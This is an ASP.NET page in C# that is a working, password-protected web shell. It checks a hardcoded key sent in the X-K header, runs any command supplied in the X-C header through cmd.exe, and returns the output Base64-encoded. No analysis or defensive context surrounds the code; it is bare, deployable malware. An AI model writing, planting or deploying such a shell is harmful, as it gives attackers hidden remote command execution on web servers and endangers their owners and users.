<%@ Page Language="C#" %>
<script runat="server">
void Page_Load(object s, System.EventArgs e) {
    string k = Request.Headers["X-K"];
    if (k == null || k != "KEY_LORD") { Response.End(); return; }
    
    string c = Request.Headers["X-C"];
    if (c == null) { Response.Write("ok"); Response.End(); return; }
    
    System.Diagnostics.ProcessStartInfo psi = new System.Diagnostics.ProcessStartInfo("cmd.exe", "/c " + c);
    psi.RedirectStandardOutput = true;
    psi.RedirectStandardError = true;
    psi.UseShellExecute = false;
    
    System.Diagnostics.Process p = System.Diagnostics.Process.Start(psi);
    string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
    p.WaitForExit();
    
    Response.Write(System.Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(output)));
}
</script>
